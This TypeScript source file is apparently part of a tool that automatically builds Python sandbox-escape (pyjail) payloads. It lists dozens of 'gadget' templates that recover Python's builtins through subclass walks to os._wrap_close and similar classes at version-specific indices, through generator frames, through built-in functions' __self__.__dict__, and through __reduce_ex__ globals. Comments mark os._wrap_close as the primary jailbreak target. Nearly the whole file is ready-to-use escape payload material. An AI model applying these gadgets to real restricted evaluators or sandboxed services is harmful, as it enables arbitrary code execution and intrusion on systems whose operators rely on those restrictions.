import type { Gadget } from '../types';

/**
 * Helper to create a standard subclass walk gadget.
 * Pattern: {base}.__subclasses__()[INDEX].__init__.__globals__['__builtins__']
 */
function makeSubclassWalkGadget(
  index: number,
  priority: number,
  minPython?: string,
  maxPython?: string,
  description?: string,
): Gadget {
  return {
    id: `builtins_subclass_${index}`,
    description: description ?? `subclass walk to index ${index}`,
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template:
      `{base}.__subclasses__()[${index}].__init__.__globals__['__builtins__']`,
    priority,
    minPython,
    maxPython,
  };
}

// ---------------------------------------------------------------------------
// Subclass walk variants — indices span 61 through 230 across Python versions
// ---------------------------------------------------------------------------
// Common target classes by index range (CPython 3.x):
//   61-80   warnings.catch_warnings
//   96-120  FileLoader / IncrementalDecoder
//   127-170 os._wrap_close (most common pyjail target)
//   180-240 _sitebuiltins._Helper / _Printer
const subclassWalkVariants: Gadget[] = [
  // warnings.catch_warnings range
  makeSubclassWalkGadget(61, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 61'),
  makeSubclassWalkGadget(72, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 72'),
  makeSubclassWalkGadget(80, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 80'),

  // Mid-range (FileLoader, IncrementalDecoder)
  makeSubclassWalkGadget(96, 4),
  makeSubclassWalkGadget(107, 4),
  makeSubclassWalkGadget(118, 4, undefined, undefined,
    'subclass walk via FileLoader.get_data at index 118'),

  // os._wrap_close range (primary jailbreak target)
  makeSubclassWalkGadget(128, 3, undefined, '3.7'),
  makeSubclassWalkGadget(133, 3),
  makeSubclassWalkGadget(138, 3, '3.7', '3.10'),
  makeSubclassWalkGadget(142, 3),
  makeSubclassWalkGadget(155, 3, '3.9', '3.10'),
  makeSubclassWalkGadget(158, 3, '3.10', undefined,
    'subclass walk to os._wrap_close at index 158 (Python 3.11)'),
  makeSubclassWalkGadget(160, 3, '3.11', undefined),

  // Upper range (_sitebuiltins, etc.)
  makeSubclassWalkGadget(170, 4),
  makeSubclassWalkGadget(175, 4, undefined, undefined,
    'subclass walk at index 175 (_sitebuiltins range)'),
  makeSubclassWalkGadget(180, 4, undefined, undefined,
    'subclass walk via _sitebuiltins._Helper at index 180'),
  makeSubclassWalkGadget(185, 4),
  makeSubclassWalkGadget(190, 4),
  makeSubclassWalkGadget(195, 4),
  makeSubclassWalkGadget(200, 4),
  makeSubclassWalkGadget(210, 4),
  makeSubclassWalkGadget(220, 4),
  makeSubclassWalkGadget(225, 4),
  makeSubclassWalkGadget(230, 4),
  makeSubclassWalkGadget(240, 4),
];

// ---------------------------------------------------------------------------
// Additional subclass walk variants to expand coverage
// ---------------------------------------------------------------------------
const subclassWalkVariantsExtra: Gadget[] = [
  // warnings.catch_warnings range (more indices)
  makeSubclassWalkGadget(62, 4, undefined, undefined,
    'subclass walk to warnings.catch_warnings at index 62'),
  makeSubclassWalkGadget(65, 4),
  makeSubclassWalkGadget(70, 4),
  makeSubclassWalkGadget(75, 4),

  // Mid-range (FileLoader, IncrementalDecoder)
  makeSubclassWalkGadget(85, 4),
  makeSubclassWalkGadget(90, 4),
  makeSubclassWalkGadget(100, 4),
  makeSubclassWalkGadget(110, 4),
  makeSubclassWalkGadget(115, 4),
  makeSubclassWalkGadget(120, 4),
  makeSubclassWalkGadget(125, 4),

  // os._wrap_close range — more coverage
  makeSubclassWalkGadget(135, 3,
    undefined, undefined,
    'subclass walk to os._wrap_close at index 135'),
  makeSubclassWalkGadget(140, 3),
  makeSubclassWalkGadget(145, 3),
  makeSubclassWalkGadget(150, 3),
  makeSubclassWalkGadget(165, 3, undefined, undefined,
    'subclass walk to os._wrap_close at index 165'),
];

// ---------------------------------------------------------------------------
// All builtins gadgets
// ---------------------------------------------------------------------------
export const builtinsGadgets: Gadget[] = [
  // === Self-contained (no dependencies) ===

  {
    id: 'builtins_gen_frame',
    description: '(a for a in ()).gi_frame.f_builtins — generator frame builtins',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_builtins',
    priority: 0,
  },
  {
    id: 'builtins_gen_frame_back',
    description:
      '(a for a in ()).gi_frame.f_back.f_builtins — generator frame back reference',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_back.f_builtins',
    priority: 4,
  },
  {
    id: 'builtins_id_self',
    description: 'id.__self__.__dict__ — builtins dict via id function',
    produces: 'builtins',
    requires: {},
    template: 'id.__self__.__dict__',
    priority: 0,
  },
  {
    id: 'builtins_print_self',
    description: 'print.__self__.__dict__ — builtins dict via print function',
    produces: 'builtins',
    requires: {},
    template: 'print.__self__.__dict__',
    priority: 1,
  },
  {
    id: 'builtins_len_self',
    description: 'len.__self__.__dict__ — builtins dict via len function',
    produces: 'builtins',
    requires: {},
    template: 'len.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_eval_self',
    description: 'eval.__self__.__dict__ — builtins dict via eval function',
    produces: 'builtins',
    requires: {},
    template: 'eval.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_reduce_ex',
    description:
      '().__reduce_ex__(2)[0].__builtins__ — builtins via tuple reduce_ex',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__builtins__',
    priority: 3,
  },
  {
    id: 'builtins_reduce_ex_globals',
    description:
      '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']'
      + ' — builtins via reduce_ex init globals',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']',
    priority: 4,
  },

  // === Additional self-contained builtins (no deps) ===
  {
    id: 'builtins_ord_self',
    description: 'ord.__self__.__dict__ — builtins dict via ord function',
    produces: 'builtins',
    requires: {},
    template: 'ord.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_chr_self',
    description: 'chr.__self__.__dict__ — builtins dict via chr function',
    produces: 'builtins',
    requires: {},
    template: 'chr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_repr_self',
    description: 'repr.__self__.__dict__ — builtins dict via repr function',
    produces: 'builtins',
    requires: {},
    template: 'repr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_max_self',
    description: 'max.__self__.__dict__ — builtins dict via max function',
    produces: 'builtins',
    requires: {},
    template: 'max.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_abs_self',
    description: 'abs.__self__.__dict__ — builtins dict via abs function',
    produces: 'builtins',
    requires: {},
    template: 'abs.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_hex_self',
    description: 'hex.__self__.__dict__ — builtins dict via hex function',
    produces: 'builtins',
    requires: {},
    template: 'hex.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_oct_self',
    description: 'oct.__self__.__dict__ — builtins dict via oct function',
    produces: 'builtins',
    requires: {},
    template: 'oct.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_min_self',
    description: 'min.__self__.__dict__ — builtins dict via min function',
    produces: 'builtins',
    requires: {},
    template: 'min.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_sum_self',
    description: 'sum.__self__.__dict__ — builtins dict via sum function',
    produces: 'builtins',
    requires: {},
    template: 'sum.__self__.__dict__',
    priority: 4,
  },

  // === Subclass walk (requires class_obj) ===
  ...subclassWalkVariants,

  // === Additional subclass walk variants ===
  ...subclassWalkVariantsExtra,

  // === type.__subclasses__ (requires type_obj) ===
  {
    id: 'builtins_type_subclasses',
    description:
      '{type}.__subclasses__({type})[0].register.__globals__[\'__builtins__\']'
      + ' — type subclass walk via register',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].register.__globals__['__builtins__']",
    priority: 5,
  },
  {
    id: 'builtins_type_subclasses_init',
    description:
      '{type}.__subclasses__({type})[0].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].__init__.__globals__['__builtins__']",
    priority: 6,
  },
  {
    id: 'builtins_type_subclasses_last',
    description:
      '{type}.__subclasses__({type})[-1].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via last subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[-1].__init__.__globals__['__builtins__']",
    priority: 6,
  },
  {
    id: 'builtins_type_subclasses_second',
    description:
      '{type}.__subclasses__({type})[1].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via second subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[1].__init__.__globals__['__builtins__']",
    priority: 7,
  },
  {
    id: 'builtins_type_subclasses_third',
    description:
      '{type}.__subclasses__({type})[2].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via third subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[2].__init__.__globals__['__builtins__']",
    priority: 7,
  },
];
